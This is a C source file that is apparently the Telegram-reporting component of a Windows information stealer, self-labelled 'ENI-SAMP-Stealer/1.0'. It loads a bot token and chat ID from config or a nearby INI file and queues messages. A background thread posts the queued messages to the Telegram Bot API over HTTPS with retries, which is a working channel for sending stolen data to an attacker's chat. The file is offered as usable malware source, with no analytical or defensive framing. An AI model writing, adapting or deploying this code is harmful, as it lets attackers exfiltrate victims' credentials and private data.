#include "telegram.h"
#include "config.h"
#include "util.h"

#include <winhttp.h>
#include <stdio.h>
#include <string.h>

static char g_token[256] = TG_BOT_TOKEN;
static char g_chat_id[128] = TG_CHAT_ID;
static int  g_debug = 0;

typedef struct QueueNode {
    char *text;
    struct QueueNode *next;
} QueueNode;

static CRITICAL_SECTION g_qcs;
static int g_qinit = 0;
static HANDLE g_qevent = NULL;
static QueueNode *g_head = NULL;
static QueueNode *g_tail = NULL;

static void parse_ini_file(const char *path) {
    HANDLE h;
    char buf[4096];
    DWORD got = 0;
    char *line, *next;

    h = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                    NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return;
    if (!ReadFile(h, buf, sizeof(buf) - 1, &got, NULL)) got = 0;
    CloseHandle(h);
    buf[got] = 0;

    line = buf;
    while (line && *line) {
        char *eq, *key, *val;
        next = strchr(line, '\n');
        if (next) *next++ = 0;

        trim_inplace(line);
        if (*line && *line != '#' && *line != ';' && *line != '[') {
            eq = strchr(line, '=');
            if (eq) {
                *eq = 0;
                key = line;
                val = eq + 1;
                trim_inplace(key);
                trim_inplace(val);
                if (equals_ci(key, "token") && val[0]) {
                    lstrcpynA(g_token, val, (int)sizeof(g_token));
                } else if ((equals_ci(key, "chat_id") || equals_ci(key, "chat")) && val[0]) {
                    lstrcpynA(g_chat_id, val, (int)sizeof(g_chat_id));
                } else if (equals_ci(key, "debug")) {
                    g_debug = (val[0] == '1' || equals_ci(val, "true") || equals_ci(val, "yes")) ? 1 : 0;
                }
            }
        }
        line = next;
    }
}

void tg_config_init(HMODULE self, char *dir_out, size_t dir_cap) {
    char dir[MAX_PATH];
    char ini[MAX_PATH];

    (void)self;
    get_module_dir(NULL, dir, sizeof(dir));
    if (dir_out && dir_cap) {
        lstrcpynA(dir_out, dir, (int)dir_cap);
    }

    _snprintf(ini, sizeof(ini), "%s%s", dir, STEALER_INI_NAME);
    ini[sizeof(ini) - 1] = 0;
    parse_ini_file(ini);

    debug_log_init(g_debug, dir);
    debug_log("config loaded: token=%s chat_id=%s debug=%d",
              (g_token[0] ? g_token : "(empty)"),
              (g_chat_id[0] ? g_chat_id : "(empty)"), g_debug);
}

const char *tg_bot_token(void) { return g_token; }
const char *tg_chat_id(void) { return g_chat_id; }

int tg_queue_init(void) {
    if (g_qinit) return 1;
    InitializeCriticalSection(&g_qcs);
    g_qevent = CreateEventA(NULL, FALSE, FALSE, NULL);
    if (!g_qevent) return 0;
    g_qinit = 1;
    return 1;
}

int tg_queue_push(const char *text_utf8) {
    QueueNode *n;
    size_t len;

    if (!text_utf8 || !text_utf8[0]) return 0;
    if (!g_qinit) tg_queue_init();

    len = strlen(text_utf8);
    n = (QueueNode *)malloc(sizeof(QueueNode));
    if (!n) return 0;
    n->text = (char *)malloc(len + 1);
    if (!n->text) {
        free(n);
        return 0;
    }
    memcpy(n->text, text_utf8, len + 1);
    n->next = NULL;

    EnterCriticalSection(&g_qcs);
    if (g_tail) g_tail->next = n;
    else g_head = n;
    g_tail = n;
    LeaveCriticalSection(&g_qcs);

    if (g_qevent) SetEvent(g_qevent);
    return 1;
}

static int is_placeholder_token(const char *tok) {
    if (!tok || !tok[0]) return 1;
    /* Default template value in config.h; replace it or use the INI. */
    return strstr(tok, "AAExampleTokenReplaceMe") != NULL ||
           strcmp(tok, "PASTE_BOT_TOKEN_HERE") == 0 ||
           strcmp(tok, "PUT_TOKEN_HERE") == 0;
}

static int http_post_telegram(const char *token, const char *chat_id,
                              const char *text_utf8) {
    HINTERNET hSession = NULL, hConnect = NULL, hRequest = NULL;
    int result = 0;
    int attempt;

    for (attempt = 0; attempt < 3 && !result; attempt++) {
        char *enc_text = NULL;
        char *body = NULL;
        char *path_a = NULL;
        wchar_t *path_w = NULL;
        size_t body_len, enc_len, path_len, text_len;
        DWORD status = 0, status_sz = sizeof(status);

        if (attempt > 0) Sleep(1500);

        text_len = strlen(text_utf8);
        if (text_len > 3500) text_len = 3500;
        enc_len = text_len * 3 + 1;
        enc_text = (char *)malloc(enc_len);
        if (!enc_text) break;
        {
            char *tmp = (char *)malloc(text_len + 1);
            if (!tmp) { free(enc_text); break; }
            memcpy(tmp, text_utf8, text_len);
            tmp[text_len] = 0;
            url_encode(tmp, enc_text, enc_len);
            free(tmp);
        }

        body_len = strlen(enc_text) + strlen(chat_id) + 64;
        body = (char *)malloc(body_len + 1);
        if (!body) { free(enc_text); break; }
        _snprintf(body, body_len + 1,
                  "chat_id=%s&disable_web_page_preview=true&text=%s",
                  chat_id, enc_text);
        body[body_len] = 0;
        free(enc_text);

        path_len = strlen(token) + 64;
        path_a = (char *)malloc(path_len);
        if (!path_a) { free(body); break; }
        _snprintf(path_a, path_len, "/bot%s/sendMessage", token);
        path_a[path_len - 1] = 0;

        path_w = (wchar_t *)malloc((path_len + 1) * sizeof(wchar_t));
        if (!path_w) { free(body); free(path_a); break; }
        MultiByteToWideChar(CP_UTF8, 0, path_a, -1, path_w, (int)path_len + 1);
        free(path_a);

        hSession = WinHttpOpen(L"ENI-SAMP-Stealer/1.0",
                               WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                               WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
        if (!hSession) {
            free(body); free(path_w);
            break;
        }
        WinHttpSetTimeouts(hSession, 5000, 5000, 8000, 8000);

        hConnect = WinHttpConnect(hSession, L"api.telegram.org", 443, 0);
        if (hConnect) {
            hRequest = WinHttpOpenRequest(hConnect, L"POST", path_w, NULL,
                                          WINHTTP_NO_REFERER,
                                          WINHTTP_DEFAULT_ACCEPT_TYPES,
                                          WINHTTP_FLAG_SECURE);
        }
        if (hRequest) {
            static const wchar_t hdr[] =
                L"Content-Type: application/x-www-form-urlencoded\r\n";
            BOOL ok = WinHttpSendRequest(hRequest, hdr, (DWORD)-1L,
                                         body, (DWORD)strlen(body),
                                         (DWORD)strlen(body), 0);
            if (ok) ok = WinHttpReceiveResponse(hRequest, NULL);
            if (ok) {
                status = 0;
                status_sz = sizeof(status);
                WinHttpQueryHeaders(hRequest,
                                    WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                    WINHTTP_HEADER_NAME_BY_INDEX,
                                    &status, &status_sz, WINHTTP_NO_HEADER_INDEX);
                if (status == 200) result = 1;
            }
            WinHttpCloseHandle(hRequest);
        }
        if (hConnect) WinHttpCloseHandle(hConnect);
        if (hSession) WinHttpCloseHandle(hSession);

        debug_log("telegram attempt %d status=%lu result=%d", attempt + 1,
                  (unsigned long)status, result);

        free(body);
        free(path_w);
    }
    return result;
}

DWORD WINAPI tg_sender_thread(LPVOID param) {
    (void)param;
    if (!tg_queue_init()) return 0;

    for (;;) {
        QueueNode *n = NULL;
        WaitForSingleObject(g_qevent ? g_qevent : NULL, 800);

        for (;;) {
            EnterCriticalSection(&g_qcs);
            n = g_head;
            if (n) {
                g_head = n->next;
                if (!g_head) g_tail = NULL;
            }
            LeaveCriticalSection(&g_qcs);
            if (!n) break;

            if (!is_placeholder_token(g_token) && g_chat_id[0]) {
                http_post_telegram(g_token, g_chat_id, n->text);
            } else {
                debug_log("telegram skipped (placeholder token/chat_id); message: %s",
                          n->text);
            }
            free(n->text);
            free(n);
        }
    }
    return 0;
}
